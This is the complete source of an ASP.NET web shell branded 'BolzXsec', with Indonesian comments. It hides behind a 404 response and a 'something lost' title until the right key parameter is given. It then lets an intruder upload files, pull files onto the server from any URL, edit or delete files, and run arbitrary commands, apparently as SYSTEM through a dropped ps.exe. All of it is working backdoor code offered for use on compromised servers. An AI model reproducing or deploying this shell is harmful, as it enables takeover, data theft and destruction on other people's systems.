<%@ Page Language="C#" Debug="true" %>
<%@ Import Namespace="System" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.Collections.Generic" %>
<%@ Import Namespace="System.Text" %>
<%@ Import Namespace="System.Net" %>
<%@ Import Namespace="System.Web" %>

<script runat="server">
    string key = "KEY_LORD"; // Ganti dengan key rahasia LORD
    string cwd = "";
    string msg = "";
    string output = "";

    void Page_Load(object sender, EventArgs e) {
        if (Request["k"] != key) { Response.StatusCode = 404; Response.End(); return; }

        // Set CWD
        string reqPath = Request["path"];
        cwd = string.IsNullOrEmpty(reqPath) ? Server.MapPath(".") : reqPath;
        
        try {
            cwd = Path.GetFullPath(cwd);
            if (!Directory.Exists(cwd)) cwd = Server.MapPath(".");
        } catch { cwd = Server.MapPath("."); }

        // Action: Upload File Biasa
        if (Request.Files.Count > 0 && Request.Files[0].FileName != "") {
            try {
                string target = Path.Combine(cwd, Path.GetFileName(Request.Files[0].FileName));
                Request.Files[0].SaveAs(target);
                msg = "<font color='green'>File Uploaded: " + target + "</font>";
            } catch (Exception ex) { msg = "<font color='red'>Upload Failed: " + ex.Message + "</font>"; }
        }

        // Action: Upload dari URL (Wget)
        string darilink = Request["darilink"];
        if (!string.IsNullOrEmpty(darilink) && !string.IsNullOrEmpty(Request["namalink"])) {
            try {
                string target = Path.Combine(cwd, Request["namalink"]);
                using (WebClient wc = new WebClient()) {
                    wc.Headers.Add("User-Agent", "Mozilla/5.0");
                    wc.DownloadFile(darilink, target);
                }
                msg = "<font color='green'>Wget Success: " + target + "</font>";
            } catch (Exception ex) { msg = "<font color='red'>Wget Failed: " + ex.Message + "</font>"; }
        }

        // Action: Create File
        if (!string.IsNullOrEmpty(Request["createfile"])) {
            try {
                string target = Path.Combine(cwd, Request["createfile"]);
                File.WriteAllText(target, "");
                msg = "<font color='green'>File Created: " + target + "</font>";
            } catch (Exception ex) { msg = "<font color='red'>Create Failed: " + ex.Message + "</font>"; }
        }

        // Action: Create Folder
        if (!string.IsNullOrEmpty(Request["createfolder"])) {
            try {
                string target = Path.Combine(cwd, Request["createfolder"]);
                Directory.CreateDirectory(target);
                msg = "<font color='green'>Folder Created: " + target + "</font>";
            } catch (Exception ex) { msg = "<font color='red'>Create Failed: " + ex.Message + "</font>"; }
        }

        // Action: Delete
        string del = Request["del"];
        if (!string.IsNullOrEmpty(del)) {
            try {
                string target = Path.Combine(cwd, del);
                if (Directory.Exists(target)) Directory.Delete(target, true);
                else if (File.Exists(target)) File.Delete(target);
                msg = "<font color='green'>Deleted: " + del + "</font>";
            } catch (Exception ex) { msg = "<font color='red'>Delete Failed: " + ex.Message + "</font>"; }
        }

        // Action: Rename
        string oldName = Request["rename_old"];
        string newName = Request["rename_new"];
        if (!string.IsNullOrEmpty(oldName) && !string.IsNullOrEmpty(newName)) {
            try {
                string target = Path.Combine(cwd, oldName);
                string newTarget = Path.Combine(cwd, newName);
                if (Directory.Exists(target)) Directory.Move(target, newTarget);
                else if (File.Exists(target)) File.Move(target, newTarget);
                msg = "<font color='green'>Renamed to: " + newName + "</font>";
            } catch (Exception ex) { msg = "<font color='red'>Rename Failed: " + ex.Message + "</font>"; }
        }

        // Action: Edit File
        if (!string.IsNullOrEmpty(Request["save_edit"]) && !string.IsNullOrEmpty(Request["edit_path"])) {
            try {
                File.WriteAllText(Request["edit_path"], Request["content"]);
                msg = "<font color='green'>Saved: " + Request["edit_path"] + "</font>";
            } catch (Exception ex) { msg = "<font color='red'>Save Failed: " + ex.Message + "</font>"; }
        }

        // Action: Command Execution (AS SYSTEM via ps.exe)
        if (!string.IsNullOrEmpty(Request["cmd"])) {
            string tempOut = Path.GetTempFileName();
            try {
                string psExe = @"C:\Windows\Temp\ps.exe";
                string cmdline = File.Exists(psExe) 
                    ? string.Format("\"{0}\" -c \"cmd /c {1} > {2}\"", psExe, Request["cmd"], tempOut)
                    : string.Format("/c {0} > {1}", Request["cmd"], tempOut);
                
                ProcessStartInfo psi = new ProcessStartInfo("cmd.exe", cmdline);
                psi.UseShellExecute = false;
                psi.CreateNoWindow = true;
                Process p = Process.Start(psi);
                p.WaitForExit();
                
                output = File.Exists(tempOut) ? File.ReadAllText(tempOut) : "[-] No output.";
                File.Delete(tempOut);
            } catch (Exception ex) { output = "[-] Cmd Failed: " + ex.Message; }
        }
    }

    string GetBreadcrumb(string path) {
        string[] parts = path.Replace("/", "\\").Split('\\');
        string current = "";
        List<string> links = new List<string>();
        foreach (string p in parts) {
            if (string.IsNullOrEmpty(p)) continue;
            current += p + "\\";
            links.Add("<a href='?k=" + key + "&path=" + Server.UrlEncode(current) + "'>" + p + "</a>");
        }
        return string.Join(" \\ ", links.ToArray());
    }
</script>

<!DOCTYPE html>
<html>
<head>
    <title>Oops, something lost</title>
    <link rel="icon" href="https://raw.githubusercontent.com/Bolz1337/tool/refs/heads/main/load.png" type="image/png">
    <style>
        body { background: #1f1f1f; color: #ffffff; font-family: "Dosis", sans-serif; padding: 20px; text-shadow: 0px 0px 1px #757575; }
        table { border: 1px #000000 dotted; table-layout: fixed; width: 100%; max-width: 900px; margin: auto; }
        td { word-wrap: break-word; padding: 5px; }
        a { color: #ffffff; text-decoration: none; }
        a:hover { color: #000000; text-shadow: 0px 0px 10px #ffffff; }
        input, select, textarea { border: 1px #000000 solid; border-radius: 5px; background: transparent; color: #fff; padding: 3px; font-family: inherit; }
        .up { cursor: pointer; }
        .first { background-color: #25383C; }
        pre { background: #161b22; padding: 10px; border-radius: 5px; color: #7ee787; overflow-x: auto; }
    </style>
</head>
<body>
<center><h2>BolzXsec</h2></center>
<table border="0" cellpadding="3" cellspacing="1" align="center">
<tr><td>
    <b>Server:</b> <%= Server.HtmlEncode(Request.ServerVariables["SERVER_SOFTWARE"]) %><br>
    <b>System:</b> <%= Server.HtmlEncode(Environment.OSVersion.ToString()) %><br>
    <b>User:</b> <%= Server.HtmlEncode(WindowsIdentity.GetCurrent().Name) %><br>
    <b>Directory:</b> <%= GetBreadcrumb(cwd) %>
    <br><br>
    <% if (!string.IsNullOrEmpty(msg)) { %><%= msg %><br><br><% } %>
</td></tr></table><br>

<table width="700" border="0" cellpadding="3" cellspacing="1" align="center">
<tr><td>
    <b>Upload File:</b><br>
    <form enctype="multipart/form-data" method="post">
        <input type="radio" name="dirnya" value="1" checked> current_dir
        <input type="radio" name="dirnya" value="2"> document_root
        <br><input type="file" name="f"> 
        <input type="submit" value="Upload" class="up">
        <br>
        <input type="text" name="darilink" placeholder="https://site.xyz/upload.txt" style="width: 300px;">
        <input type="text" name="namalink" size="10" placeholder="file.txt">
        <input type="submit" value="Wget" class="up">
    </form>

    <b>Create File:</b>
    <form method="post"><input type="text" name="createfile" placeholder="newfile.txt" required> <input type="submit" value="Create" class="up"></form>

    <b>Create Folder:</b>
    <form method="post"><input type="text" name="createfolder" placeholder="newfolder" required> <input type="submit" value="Create" class="up"></form>

    <b>Command (AS SYSTEM):</b>
    <form method="post">
        <input type="text" name="cmd" placeholder="whoami /all" style="width: 70%;">
        <input type="submit" value="Run" class="up">
    </form>
    <% if (!string.IsNullOrEmpty(output)) { %><pre><%= Server.HtmlEncode(output) %></pre><% } %>
</td></tr>
</table><br>

<%
    // List Files
    try {
        string[] dirs = Directory.GetDirectories(cwd);
        string[] files = Directory.GetFiles(cwd);
        
        Response.Write("<div id='content'><table width='700' border='0' cellpadding='3' cellspacing='1' align='center'>");
        Response.Write("<tr class='first'><td><center>Name</center></td><td><center>Size</center></td><td><center>Options</center></td></tr>");

        // Tampilkan Directories
        foreach (string d in dirs) {
            string name = Path.GetFileName(d);
            Response.Write("<tr><td><a href='?k=" + key + "&path=" + Server.UrlEncode(d) + "'>" + Server.HtmlEncode(name) + "/</a></td><td><center>--</center></td><td><center>");
            Response.Write("<a href='?k=" + key + "&path=" + Server.UrlEncode(cwd) + "&del=" + Server.UrlEncode(name) + "' onclick=\"return confirm('Delete folder?')\">del</a></center></td></tr>");
        }

        // Tampilkan Files
        foreach (string f in files) {
            string name = Path.GetFileName(f);
            long size = new FileInfo(f).Length / 1024;
            string sizeStr = size >= 1024 ? (size/1024) + " MB" : size + " KB";
            Response.Write("<tr><td><a href='?k=" + key + "&path=" + Server.UrlEncode(cwd) + "&edit=" + Server.UrlEncode(name) + "'>" + Server.HtmlEncode(name) + "</a></td><td><center>" + sizeStr + "</center></td><td><center>");
            Response.Write("<a href='?k=" + key + "&path=" + Server.UrlEncode(cwd) + "&edit=" + Server.UrlEncode(name) + "'>edit</a> | ");
            Response.Write("<a href='?k=" + key + "&path=" + Server.UrlEncode(cwd) + "&del=" + Server.UrlEncode(name) + "' onclick=\"return confirm('Delete file?')\">del</a></center></td></tr>");
        }
        
        Response.Write("</table></div>");
    } catch (Exception ex) {
        Response.Write("<center><font color='red'>Cannot read directory: " + ex.Message + "</font></center>");
    }
%>

<%
    // Edit Modal
    string edit = Request["edit"];
    if (!string.IsNullOrEmpty(edit)) {
        string editPath = Path.Combine(cwd, edit);
        try {
            string content = File.ReadAllText(editPath);
            %>
            <br><table width="700" border="0" cellpadding="3" cellspacing="1" align="center">
            <tr class="first"><td>Edit File: <%= Server.HtmlEncode(edit) %></td></tr>
            <tr><td>
                <form method="post">
                    <textarea name="content" rows="15" style="width: 100%;"><%= Server.HtmlEncode(content) %></textarea><br>
                    <input type="hidden" name="edit_path" value="<%= Server.HtmlEncode(editPath) %>">
                    <input type="submit" name="save_edit" value="Save" class="up">
                </form>
            </td></tr>
            </table>
            <%
        } catch (Exception ex) { Response.Write("<center><font color='red'>Cannot edit file: " + ex.Message + "</font></center>"); }
    }
%>

<center><br>&copy; 2025 BolzXsec</center>
</body>
</html>
